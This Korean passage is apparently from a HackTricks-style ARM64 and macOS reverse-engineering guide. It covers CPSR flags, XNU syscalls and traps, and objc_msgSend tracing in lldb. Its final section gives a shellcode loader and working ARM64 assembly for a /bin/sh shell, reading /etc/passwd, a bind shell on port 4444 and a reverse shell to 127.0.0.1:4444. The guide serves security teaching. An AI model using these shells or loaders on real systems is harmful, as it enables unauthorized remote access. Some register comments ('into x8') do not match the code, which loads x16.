이는 예외가 발생했을 때 프로세서 상태를 `CPSR`에서 해당 예외 처리 모드의 `SPSR`로 **저장**하는 방식으로 이루어집니다. 예외에서 복귀할 때는 **`CPSR`** 을 **`SPSR`** 에서 복원합니다.

### <span class="translation-source-anchor" id="cpsr---current-program-status-register"></span>CPSR - 현재 프로그램 상태 레지스터

AArch32에서 CPSR은 AArch64의 **`PSTATE`** 와 유사하게 작동하며, 예외가 발생하면 나중에 실행을 복원할 수 있도록 **`SPSR_ELx`** 에도 저장됩니다.

<figure><img src="../../../images/image (1197).png" alt=""><figcaption></figcaption></figure>

필드는 몇 개의 그룹으로 나뉩니다.

- 응용 프로그램 상태 레지스터(APSR): 산술 플래그이며 EL0에서 접근 가능
- 실행 상태 레지스터: 프로세스 동작(OS에서 관리)

#### <span class="translation-source-anchor" id="application-program-status-register-apsr"></span>응용 프로그램 상태 레지스터(APSR)

- **`N`**, **`Z`**, **`C`**, **`V`** 플래그(AArch64와 동일)
- **`Q`** 플래그: 전용 포화 산술 명령어를 실행하는 동안 **정수 포화가 발생하면** 1로 설정됩니다. **`1`** 로 설정되면 수동으로 0으로 설정할 때까지 그 값을 유지합니다. 또한 이 값을 암묵적으로 확인하는 명령어는 없으므로 직접 읽어야 합니다.
- **`GE`** (크거나 같음) 플래그: "병렬 덧셈" 및 "병렬 뺄셈"과 같은 SIMD(단일 명령어, 다중 데이터) 연산에 사용됩니다. 이러한 연산을 통해 하나의 명령어로 여러 데이터 요소를 처리할 수 있습니다.

  예를 들어 **`UADD8`** 명령어는 (두 개의 32비트 피연산자에서) 4쌍의 바이트를 병렬로 **더한 뒤** 결과를 32비트 레지스터에 저장합니다. 그런 다음 이러한 결과를 바탕으로 **`APSR`의 `GE` 플래그를 설정합니다** . 각 GE 플래그는 바이트 덧셈 중 하나에 대응하며, 해당 바이트 쌍의 덧셈에서 **오버플로가 발생했는지** 나타냅니다.

  **`SEL`** 명령어는 이 GE 플래그를 사용해 조건부 동작을 수행합니다.

#### <span class="translation-source-anchor" id="execution-state-registers"></span>실행 상태 레지스터

- **`J`** 및 **`T`** 비트: **`J`** 는 0이어야 하며, **`T`** 가 0이면 명령어 집합 A32를 사용하고, 1이면 T32를 사용합니다.
- **IT 블록 상태 레지스터** (`ITSTATE`): 비트 10~15 및 25~26입니다. 이 비트는 **`IT`** 가 접두사로 붙은 그룹 내 명령어의 조건을 저장합니다.
- **`E`** 비트: **엔디언**을 나타냅니다.
- **모드 및 예외 마스크 비트** (0~4): 현재 실행 상태를 결정합니다. **다섯 번째** 비트는 프로그램이 32비트(1)로 실행되는지, 64비트(0)로 실행되는지 나타냅니다. 나머지 4개는 **현재 사용 중인 예외 모드** (예외가 발생해 처리 중인 경우)를 나타냅니다. 설정된 값은 처리 중에 또 다른 예외가 발생할 경우 **현재 우선순위를 나타냅니다** .

<figure><img src="../../../images/image (1200).png" alt=""><figcaption></figcaption></figure>

- **`AIF`**: **`A`**, `I`, `F` 비트를 사용해 특정 예외를 비활성화할 수 있습니다. **`A`** 가 1이면 **비동기 중단**이 발생합니다. **`I`** 는 외부 하드웨어 **인터럽트 요청** (IRQ)에 응답하도록 설정하며, F는 **빠른 인터럽트 요청** (FIR)과 관련이 있습니다.

## macOS

### <span class="translation-source-anchor" id="bsd-syscalls"></span>BSD 시스템 호출

[**syscalls.master**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master)를 확인하거나 `cat /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/include/sys/syscall.h`를 실행하세요. BSD 시스템 호출의 경우 **x16 > 0**입니다.

### <span class="translation-source-anchor" id="mach-traps"></span>Mach 트랩

[**syscall_sw.c**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/kern/syscall_sw.c.auto.html)에서 `mach_trap_table`을, [**mach_traps.h**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/mach/mach_traps.h)에서 프로토타입을 확인하세요. Mach 트랩의 최대 개수는 `MACH_TRAP_TABLE_COUNT` = 128입니다. Mach 트랩은 **x16 < 0**이므로, 앞의 목록에 있는 번호 앞에 **마이너스 기호**를 붙여 호출해야 합니다. **`_kernelrpc_mach_vm_allocate_trap`** 은 **`-10`** 입니다.

역어셈블러에서 **`libsystem_kernel.dylib`** 을 확인하면 이 시스템 호출(BSD 및 Mach)을 호출하는 방법도 알 수 있습니다:

```bash
# macOS
dyldex -e libsystem_kernel.dylib /System/Volumes/Preboot/Cryptexes/OS/System/Library/dyld/dyld_shared_cache_arm64e

# iOS
dyldex -e libsystem_kernel.dylib /System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64
```

또한 **Ida**와 **Ghidra**는 캐시를 전달하기만 하면 캐시에서 **특정 dylib**를 디컴파일할 수도 있습니다.

> [!TIP]
> 때로는 **소스 코드**를 확인하는 것**보다** **`libsystem_kernel.dylib`** 의 **디컴파일된** 코드를 확인하는 편이 더 쉽습니다. 여러 시스템 호출(BSD 및 Mach)의 코드는 스크립트를 통해 생성되기 때문에(소스 코드의 주석을 확인 (소스 코드의 주석 참조) 반면 dylib에서는 실제로 호출되는 항목을 확인할 수 있습니다.

### <span class="translation-source-anchor" id="machdep-calls"></span>machdep 호출

XNU는 machine dependent라고 불리는 또 다른 유형의 호출을 지원합니다. 이러한 호출의 번호는 아키텍처에 따라 달라지며, 호출이나 번호가 계속 동일하게 유지된다는 보장은 없습니다.

### <span class="translation-source-anchor" id="comm-page"></span>comm 페이지

이는 커널이 소유하는 메모리 페이지로, 모든 사용자 프로세스의 주소 공간에 매핑됩니다. 커널 서비스 중 사용 빈도가 매우 높아 이러한 전환을 거치는 것이 비효율적일 수 있는 경우, 시스템 호출을 사용하는 것보다 사용자 모드에서 커널 공간으로 더 빠르게 전환하기 위한 것입니다.

예를 들어 `gettimeofdate` 호출은 comm 페이지에서 `timeval` 값을 직접 읽습니다.

### objc_msgSend

이 함수는 Objective-C 객체에 메시지를 전달하기 때문에 Objective-C와 Swift 바이너리에서 흔히 볼 수 있습니다.

매개변수([문서에서 자세히 알아보기](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)):<sup>[[4]](#references)</sup>

- x0: self -> 인스턴스에 대한 포인터
- x1: op -> 메서드의 셀렉터
- x2... -> 호출된 메서드의 나머지 인수

따라서 이 함수로 분기하기 전에 중단점을 설정하면, lldb에서 무엇이 호출되는지 쉽게 확인할 수 있습니다(이 예제에서는 객체가 명령을 실행할 `NSConcreteTask`의 객체를 호출합니다):

```bash
# Right in the line were objc_msgSend will be called
(lldb) po $x0
<NSConcreteTask: 0x1052308e0>

(lldb) x/s $x1
0x1736d3a6e: "launch"

(lldb) po [$x0 launchPath]
/bin/sh

(lldb) po [$x0 arguments]
<__NSArrayI 0x1736801e0>(
-c,
whoami
)
```

> [!TIP]
> 환경 변수 **`NSObjCMessageLoggingEnabled=1`** 을 설정하면 이 함수가 호출될 때 `/tmp/msgSends-pid`와 같은 파일에 기록할 수 있습니다.
>
> 또한 **`OBJC_HELP=1`** 을 설정하고 바이너리를 실행하면 특정 Objective-C 동작이 발생할 때 **기록하는** 데 사용할 수 있는 다른 환경 변수도 확인할 수 있습니다.

이 함수가 호출되면 표시된 인스턴스의 호출 대상 메서드를 찾아야 하며, 이를 위해 다음과 같은 여러 검색을 수행합니다:

- 낙관적 캐시 조회를 수행합니다:
  - 성공하면 완료합니다
- runtimeLock을 획득합니다(읽기)
  - (realize && !cls->realized)이면 클래스를 실현합니다
  - (initialize && !cls->initialized)이면 클래스를 초기화합니다
- 클래스 자체의 캐시를 검색합니다:
  - 성공하면 완료합니다
- 클래스 메서드 목록을 검색합니다:
  - 찾으면 캐시를 채우고 완료합니다
- 상위 클래스의 캐시를 검색합니다:
  - 성공하면 완료
- 슈퍼클래스 메서드 목록을 확인합니다:
  - 찾으면 캐시에 채우고 완료
- (resolver인 경우) 메서드 resolver를 시도하고 클래스 조회부터 반복합니다
- 여기까지 왔다면(= 다른 모든 방법이 실패했다면) 포워더를 시도합니다

### <span class="translation-source-anchor" id="shellcodes"></span>셸코드

컴파일:

```bash
as -o shell.o shell.s
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib

# You could also use this
ld -o shell shell.o -syslibroot $(xcrun -sdk macosx --show-sdk-path) -lSystem
```

바이트 추출:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done
```

최신 macOS의 경우:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/fc0742e9ebaf67c6a50f4c38d59459596e0a6c5d/helper/extract.sh
for s in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n $s | awk '{for (i = 7; i > 0; i -= 2) {printf "\\x" substr($0, i, 2)}}'
done
```

<details>

<summary>셸코드를 테스트하는 C 코드</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### <span class="translation-source-anchor" id="shell"></span>셸

[**여기**](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s)에서 가져와 설명했습니다.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="with adr"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    ; We are going to build the string "/bin/sh" and place it on the stack.

    mov  x1, #0x622F  ; Move the lower half of "/bi" into x1. 0x62 = 'b', 0x2F = '/'.
    movk x1, #0x6E69, lsl #16 ; Move the next half of "/bin" into x1, shifted left by 16. 0x6E = 'n', 0x69 = 'i'.
    movk x1, #0x732F, lsl #32 ; Move the first half of "/sh" into x1, shifted left by 32. 0x73 = 's', 0x2F = '/'.
    movk x1, #0x68, lsl #48   ; Move the last part of "/sh" into x1, shifted left by 48. 0x68 = 'h'.

    str  x1, [sp, #-8] ; Store the value of x1 (the "/bin/sh" string) at the location `sp - 8`.

    ; Prepare arguments for the execve syscall.

    mov  x1, #8       ; Set x1 to 8.
    sub  x0, sp, x1   ; Subtract x1 (8) from the stack pointer (sp) and store the result in x0. This is the address of "/bin/sh" string on the stack.
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.

    ; Make the syscall.

    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

```

{{#endtab}}

{{#tab name="with adr for linux"}}

```armasm
; From https://8ksec.io/arm64-reversing-and-exploitation-part-5-writing-shellcode-8ksec-blogs/
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>cat으로 읽기

이 예제는 `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)`을 호출합니다. 레지스터 `x1`은 두 문자열에 대한 포인터가 들어 있는 널 종료 인수 벡터를 가리킵니다.

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the execve syscall
    sub sp, sp, #48        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, cat_path
    str x0, [x1]           ; Store the address of "/bin/cat" as the first argument
    adr x0, passwd_path    ; Get the address of "/etc/passwd"
    str x0, [x1, #8]       ; Store the address of "/etc/passwd" as the second argument
    str xzr, [x1, #16]     ; Store NULL as the third argument (end of arguments)

    adr x0, cat_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


cat_path: .asciz "/bin/cat"
.align 2
passwd_path: .asciz "/etc/passwd"
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh-from-a-fork-so-the-main-process-is-not-killed"></span>메인 프로세스가 종료되지 않도록 fork를 사용해 셸에서 명령을 호출합니다

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the fork syscall
    mov x16, #2            ; Load the syscall number for fork (2) into x8
    svc 0                  ; Make the syscall
    cmp x1, #0             ; In macOS, if x1 == 0, it's parent process, https://opensource.apple.com/source/xnu/xnu-7195.81.3/libsyscall/custom/__fork.s.auto.html
    beq _loop              ; If not child process, loop

    ; Prepare the arguments for the execve syscall

    sub sp, sp, #64        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, sh_path
    str x0, [x1]           ; Store the address of "/bin/sh" as the first argument
    adr x0, sh_c_option    ; Get the address of "-c"
    str x0, [x1, #8]       ; Store the address of "-c" as the second argument
    adr x0, touch_command  ; Get the address of "touch /tmp/lalala"
    str x0, [x1, #16]      ; Store the address of "touch /tmp/lalala" as the third argument
    str xzr, [x1, #24]     ; Store NULL as the fourth argument (end of arguments)

    adr x0, sh_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


_exit:
    mov x16, #1            ; Load the syscall number for exit (1) into x8
    mov x0, #0             ; Set exit status code to 0
    svc 0                  ; Make the syscall

_loop: b _loop

sh_path: .asciz "/bin/sh"
.align 2
sh_c_option: .asciz "-c"
.align 2
touch_command: .asciz "touch /tmp/lalala"
```

#### <span class="translation-source-anchor" id="bind-shell"></span>바인드 셸

[https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s)에서 포트 **4444**로 바인드 셸<sup>[[2]](#references)</sup>

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_bind:
    /*
     * bind(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 0.0.0.0 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #104
    svc  #0x1337

call_listen:
    // listen(s, 2)
    mvn  x0, x3
    lsr  x1, x2, #3
    mov  x16, #106
    svc  #0x1337

call_accept:
    // c = accept(s, 0, 0)
    mvn  x0, x3
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #30
    svc  #0x1337

    mvn  x3, x0
    lsr  x2, x16, #4
    lsl  x2, x2, #2

call_dup:
    // dup(c, 2) -> dup(c, 1) -> dup(c, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>리버스 셸

[https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s)에서 **127.0.0.1:4444**로 리버스 셸<sup>[[3]](#references)</sup>

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_connect:
    /*
     * connect(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 127.0.0.1 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    movk x1, #0x007F, lsl #32
    movk x1, #0x0100, lsl #48
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #98
    svc  #0x1337

    lsr  x2, x2, #2

call_dup:
    // dup(s, 2) -> dup(s, 1) -> dup(s, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [daem0nc0re/macOS_ARM64_Shellcode - shell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s)
- [2] [daem0nc0re/macOS_ARM64_Shellcode - bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s)
- [3] [daem0nc0re/macOS_ARM64_Shellcode - reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s)
- [4] [Apple 개발자 - 712 Objc Msgsend](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)
- [5] [Arm - A-profile 아키텍처용 Arm 아키텍처 레퍼런스 매뉴얼](https://developer.arm.com/documentation/ddi0487/latest)
- [6] [Apple 플랫폼 보안 - 운영 체제 무결성](https://support.apple.com/guide/security/sec8b776536b/web)

{{#include ../../../banners/hacktricks-training.md}}
